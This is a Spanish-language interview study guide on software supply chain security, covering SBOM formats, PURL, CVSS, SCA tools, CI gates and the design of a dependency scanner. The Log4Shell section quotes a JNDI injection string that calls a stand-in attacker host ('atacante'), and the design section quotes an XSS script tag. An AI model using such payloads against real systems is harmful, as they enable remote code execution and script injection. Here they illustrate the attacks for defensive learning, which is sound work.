# Guía de Aprendizaje — Seguridad de la Cadena de Suministro de Software (SBOM, SCA & DevSecOps)

> Material de estudio técnico para **Orlando Mo Chen** sobre cómo explicar, defender y extender `escaner-dependencias-sbom` en entrevistas técnicas de **Ciberseguridad, AppSec y DevSecOps**.

---

## 1. ¿Qué es la Seguridad de la Cadena de Suministro de Software (Software Supply Chain Security)?

Cuando desarrollas una aplicación moderna, rara vez escribes más del 15–20% del código que termina ejecutándose en producción. El resto corresponde a **dependencias de terceros** (librerías open-source en PyPI, npm, Maven, contenedores base, plugins de CI/CD y herramientas de compilación).

Un **ataque a la cadena de suministro** consiste en comprometer o explotar uno de esos componentes externos para afectar simultáneamente a miles de organizaciones que confían en él.

### Casos Históricos Clave que Debes Dominar

1. **Log4Shell (`CVE-2021-44228`, CVSS 10.0 — Diciembre 2021):**
   - **Qué pasó:** La librería Java `log4j-core` evaluaba expresiones JNDI (`${jndi:ldap://atacante/exploit}`) dentro de cadenas registradas en logs. Bastaba enviar un header HTTP (`User-Agent`) malicioso para lograr **RCE (Remote Code Execution)** sin autenticación.
   - **Lección DevSecOps:** Muchas empresas ni siquiera sabían *dónde* usaban `log4j-core` porque era una **dependencia transitiva** oculta dentro de otros frameworks. Ese incidente disparó la adopción global del **SBOM**.
2. **SolarWinds SUNBURST (2020):**
   - **Qué pasó:** Atacantes comprometieron el servidor de compilación (build pipeline) de SolarWinds Orion e inyectaron un backdoor firmado digitalmente en una actualización legítima distribuida a ~18,000 organizaciones (incluyendo agencias gubernamentales).
   - **Lección DevSecOps:** Impulsó la **Orden Ejecutiva 14028** de EE.UU., el marco **NIST SSDF (SP 800-218)** y el estándar **SLSA (Supply-chain Levels for Software Artifacts)** para asegurar pipelines de build y trazabilidad de artefactos.
3. **Spring4Shell (`CVE-2022-22965`, CVSS 9.8 — Marzo 2022):**
   - **Qué pasó:** En aplicaciones Java con `spring-webmvc` sobre JDK 9+, el mecanismo de *data binding* permitía manipular el `ClassLoader` vía parámetros HTTP y escribir un webshell remoto.
4. **Ataques a ecosistemas de paquetes (Typosquatting & Dependency Confusion):**
   - Publicación de paquetes falsos con nombres parecidos a librerías populares (`reqeusts` en vez de `requests`) o con el mismo nombre de paquetes privados internos en repositorios públicos para secuestrar el instalador (`pip` / `npm`).

---

## 2. ¿Qué es un SBOM? CycloneDX vs SPDX y el Estándar PURL

Un **SBOM (Software Bill of Materials)** es la "tabla nutricional" o "lista de ingredientes" legible por máquina de todos los componentes, versiones, licencias y relaciones de una pieza de software.

### Comparativa: CycloneDX vs SPDX

| Criterio | **CycloneDX** (OWASP) | **SPDX** (Linux Foundation / ISO 5962) |
| :--- | :--- | :--- |
| **Enfoque principal** | **Seguridad / AppSec / DevSecOps** (vulnerabilidades, VEX, servicios, criptografía CBOM) | **Cumplimiento legal y licencias** (open-source compliance, propiedad intelectual) |
| **Formatos soportados** | JSON, XML, Protobuf | JSON, Tag-Value, RDF, YAML, SPDX 3.0 |
| **Soporte nativo de CVEs / VEX** | Sí (bloque `vulnerabilities` nativo desde v1.4/1.5) | Limitado en v2.3; ampliado en SPDX 3.0 |
| **Ecosistema típico** | OWASP Dependency-Track, Trivy, Syft, Grype, GitHub | Yocto, auditorías legales ISO, grandes fabricantes |
| **Usado en este proyecto** | **Sí — CycloneDX 1.5 JSON (`reports/sbom_cyclonedx.json`)** | — |

### ¿Qué es un PURL (Package URL)?

Un **PURL** es un identificador universal estandarizado (`purl-spec`) para nombrar cualquier paquete sin ambigüedad entre ecosistemas:

```text
pkg:<tipo>/<namespace>/<nombre>@<versión>
```

Ejemplos reales generados por este proyecto:
- **PyPI:** `pkg:pypi/pyyaml@5.3.1` (normalizado en minúsculas según PEP 503).
- **npm:** `pkg:npm/lodash@4.17.18` (y para paquetes con scope: `pkg:npm/%40scope/helper@2.3.4`).
- **Maven:** `pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1` (`groupId` actúa como `namespace`).

**¿Por qué usar PURL en vez de solo el nombre del paquete?** Porque `requests` en PyPI y un paquete hipotético `requests` en npm son completamente distintos; el PURL elimina colisiones y permite cruzar automáticamente inventarios contra **OSV.dev**, **NVD** y **Dependency-Track**.

---

## 3. CVSS v3.1, CVE, CWE y VEX

- **CVE (Common Vulnerabilities and Exposures):** Identificador único de una vulnerabilidad pública específica (ej. `CVE-2021-44228`).
- **CWE (Common Weakness Enumeration):** Categoría raíz de la debilidad de programación que originó el fallo (ej. `CWE-79` XSS, `CWE-89` SQL Injection, `CWE-502` Deserialización Insegura, `CWE-1321` Prototype Pollution).
- **CVSS v3.1 (Common Vulnerability Scoring System):** Puntaje estándar de **0.0 a 10.0** que mide la severidad técnica a partir de métricas base:
  - *Explotabilidad:* Vector de Ataque (`AV`: Network/Adjacent/Local/Physical), Complejidad (`AC`), Privilegios Requeridos (`PR`), Interacción del Usuario (`UI`).
  - *Alcance (`S`):* Unchanged vs Changed (si el impacto salta a otro componente de seguridad).
  - *Impacto (Tríada CIA):* Confidencialidad (`C`), Integridad (`I`), Disponibilidad (`A`).
- **Rangos oficiales CVSS v3.1:**
  - `9.0 – 10.0` → **CRITICAL** (ej. Log4Shell `10.0`, Spring4Shell `9.8`)
  - `7.0 – 8.9` → **HIGH** (ej. Pillow RCE `8.1`, jsonwebtoken `7.6`, lodash `7.4` / `7.2`)
  - `4.0 – 6.9` → **MEDIUM** (ej. axios XSRF `6.5`, Jinja2 XSS `6.1`, express Open Redirect `6.1`)
  - `0.1 – 3.9` → **LOW** (ej. pip VCS argument injection `3.3`)
- **VEX (Vulnerability Exploitability eXchange):** Documento complementario al SBOM que indica si un CVE presente en una dependencia es realmente **explotable o no afectado** en tu contexto (por ejemplo, si el código nunca llama a la función vulnerable `PIL.ImageMath.eval`).

---

## 4. Herramientas SCA del Mundo Real (Ecosistema DevSecOps)

**SCA (Software Composition Analysis)** es la disciplina que detecta vulnerabilidades y licencias en librerías de terceros (a diferencia de **SAST**, que analiza tu propio código fuente como Bandit o Semgrep, y **DAST**, que prueba la app en ejecución como OWASP ZAP).

| Herramienta | Tipo | Uso Principal en la Industria |
| :--- | :--- | :--- |
| **Syft** (Anchore) | Generador SBOM | Genera SBOM CycloneDX / SPDX desde repositorios e imágenes Docker. |
| **Grype** (Anchore) | Escáner SCA | Consume un SBOM de Syft o una imagen y busca CVEs contra NVD/GHSA/OSV. |
| **Trivy** (Aqua Security) | Todo-en-uno | Escanea dependencias, imágenes Docker, Terraform (IaC), secretos y genera SBOM. |
| **GitHub Dependabot** | SCA + PRs automáticos | Abre Pull Requests automáticos cuando detecta CVEs o nuevas versiones (configurado en `.github/dependabot.yml`). |
| **OWASP Dependency-Check** | Escáner SCA | Muy usado en proyectos Java/Maven y .NET corporativos contra NVD. |
| **OWASP Dependency-Track** | Plataforma SBOM | Ingiere SBOMs CycloneDX continuamente y alerta si mañana surge un CVE nuevo en un software desplegado hace meses. |

---

## 5. CI Security Gates y Shift-Left Security

Integrar el escáner en CI/CD (`.github/workflows/ci.yml`) aplica el principio **Shift-Left**: detectar un paquete vulnerable durante el Pull Request cuesta minutos, mientras que parchar un incidente en producción cuesta días y reputación.

En este proyecto implementamos dos puertas de calidad:
- `--fail-on-critical`: falla el pipeline (`exit code 1`) ante cualquier CVE `CRITICAL` (`CVSS >= 9.0`). Ideal como primera fase de adopción para evitar fricción excesiva.
- `--fail-on-high`: falla el pipeline ante cualquier CVE `HIGH` o `CRITICAL` (`CVSS >= 7.0`). Estándar común en aplicaciones bancarias o expuestas a Internet.

---

## 6. Decisiones de Diseño Seguro en Este Proyecto

1. **Parser `pom.xml` sin `xml.etree.ElementTree` (`src/parsers.py`):**
   - La biblioteca estándar `xml.etree` es vulnerable a ataques XML (Billion Laughs / expansión de entidades) y dispara advertencias SAST (`Bandit B314/B405`).
   - Al usar un parser limpio de bloques regex que primero elimina comentarios XML (`<!-- ... -->`) y `<build>`/`<dependencyManagement>`, el código queda 100% libre de dependencias externas y **Bandit-clean**.
2. **Comparador SemVer/PEP 440 con relleno de ceros (`src/cve_auditor.py`):**
   - En Python, `(5, 4) < (5, 4, 0)` es `True` si comparas tuplas de distinta longitud. Nuestro comparador normaliza las longitudes con ceros a la derecha y ordena correctamente tags pre-release (`2.0.0-beta9 < 2.0.0`).
3. **Prevención de XSS en el reporte HTML (`src/html_report.py`):**
   - Un manifiesto malicioso podría incluir `<script>alert(1)</script>` en el nombre de una librería o archivo. Cada campo dinámico pasa por `html.escape(..., quote=True)`, verificado mediante prueba unitaria dedicada (`test_html_report_xss_escaping`).

---

## 7. Nueve Preguntas y Respuestas de Entrevista Técnica

### 1. ¿Cuál es la diferencia entre SAST, DAST y SCA?
- **SAST (Static Application Security Testing):** Analiza tu *propio código fuente* sin ejecutarlo (ej. Bandit en Python, SonarQube, Semgrep) buscando bugs como SQLi, `eval()`, secretos hardcodeados.
- **SCA (Software Composition Analysis):** Analiza tus *dependencias de terceros* (librerías, frameworks, lockfiles) comparándolas contra bases CVE y políticas de licencias (ej. Trivy, Grype, Dependabot, este proyecto).
- **DAST (Dynamic Application Security Testing):** Prueba la aplicación *en ejecución* desde afuera enviando peticiones HTTP (ej. OWASP ZAP, Burp Suite) para detectar errores de configuración, headers, auth o XSS en runtime.

### 2. ¿Para qué sirve generar un SBOM si ya corro un escáner de vulnerabilidades en el CI?
Porque el escáner del CI solo te da una foto del *día del build*. Si despliegas hoy una app con `log4j-core 2.14.1` antes de que exista `CVE-2021-44228`, el CI pasará en verde. Cuando el CVE salga meses después, si guardaste el **SBOM CycloneDX** en una plataforma como Dependency-Track, puedes saber en segundos qué microservicios en producción contienen `pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1` sin tener que reconstruir ni re-escanear cientos de repositorios.

### 3. ¿Cuál es la diferencia entre CycloneDX y SPDX?
Ambos son estándares abiertos de SBOM reconocidos por CISA y NTIA. **CycloneDX** (respaldado por OWASP) nació orientado a casos de uso de **ciberseguridad y AppSec** (soporta nativamente vulnerabilidades, VEX, servicios y dependencias). **SPDX** (Linux Foundation, estándar ISO 5962) surgió con foco en **cumplimiento legal y licenciamiento open-source**, aunque en su versión 3.0 también amplió perfiles de seguridad.

### 4. ¿Qué es un PURL y por qué lo incluiste en tu SBOM?
Un **Package URL (PURL)** como `pkg:pypi/cryptography@41.0.3` o `pkg:maven/org.springframework/spring-webmvc@5.3.17` es un formato estándar e inequívoco que identifica ecosistema, namespace/grupo, nombre y versión de un paquete. Permite interoperar con herramientas de la industria (Grype, Dependency-Track, OSV.dev) sin depender de nombres ambiguos.

### 5. ¿Por qué no debemos depender únicamente del puntaje base CVSS para priorizar remediaciones?
El puntaje base CVSS v3.1 mide la severidad teórica en el peor escenario, pero no considera **alcanzabilidad (reachability)** ni **probabilidad real de explotación**. En la práctica profesional combinamos CVSS con:
- **EPSS (Exploit Prediction Scoring System):** probabilidad de explotación en los próximos 30 días.
- **CISA KEV (Known Exploited Vulnerabilities):** CVEs que ya están siendo explotados activamente en la naturaleza.
- **Contexto del activo:** si la librería es `devDependencies` / `test` (`scope: optional`) o corre expuesta a Internet en producción (`scope: required`).

### 6. ¿Qué diferencia hay entre dependencias directas y transitivas? ¿Cómo abordarías las transitivas?
Las **directas** son las que declaras en `requirements.txt`, `package.json` o `pom.xml`. Las **transitivas** son las dependencias *de tus dependencias* (pueden representar >70% del árbol real). Para cubrir transitivas en producción, los escáneres parsean **lockfiles resueltos** (`package-lock.json`, `poetry.lock`, `requirements.lock`) o el árbol resuelto por el build tool (`mvn dependency:tree`, `pip freeze`).

### 7. ¿Por qué evitaste usar `xml.etree.ElementTree` al parsear `pom.xml`?
Los parsers XML estándar de Python pueden ser susceptibles a vulnerabilidades XML (como expansión exponencial de entidades / Billion Laughs) y herramientas SAST como **Bandit** los marcan con alertas `B314`/`B405`. Para extraer bloques bien acotados (`<properties>` y `<dependencies>`), un parser regex puro sin `xml.etree` (o usar `defusedxml` cuando se necesita DOM completo) elimina esa superficie de ataque y mantiene cero dependencias adicionales.

### 8. ¿Cómo diseñas un CI Security Gate sin bloquear innecesariamente al equipo de desarrollo?
Implementando una adopción progresiva:
1. **Fase 1 (Visibilidad):** Ejecutar el escáner en modo informativo, publicar el reporte HTML/SBOM como artefacto y medir la línea base.
2. **Fase 2 (Umbral crítico):** Activar `--fail-on-critical` solo para CVEs `CRITICAL` nuevos o con parche disponible.
3. **Fase 3 (Madurez):** Subir a `--fail-on-high`, distinguir dependencias de producción (`required`) frente a desarrollo (`optional`), y gestionar excepciones documentadas con fecha de expiración (VEX / risk acceptance).

### 9. ¿Cómo evolucionarías este escáner para un entorno productivo bancario?
1. Integrar consultas en vivo o caché local sincronizada con **OSV.dev API** / **NVD API v2** y el catálogo **CISA KEV**.
2. Soportar lockfiles (`package-lock.json`, `yarn.lock`, `poetry.lock`, `uv.lock`, `go.sum`) para capturar el 100% de dependencias transitivas y hashes criptográficos (SHA-256) por componente.
3. Firmar el SBOM generado con **Sigstore Cosign** e ingerirlo automáticamente en **OWASP Dependency-Track** para monitoreo continuo post-despliegue.
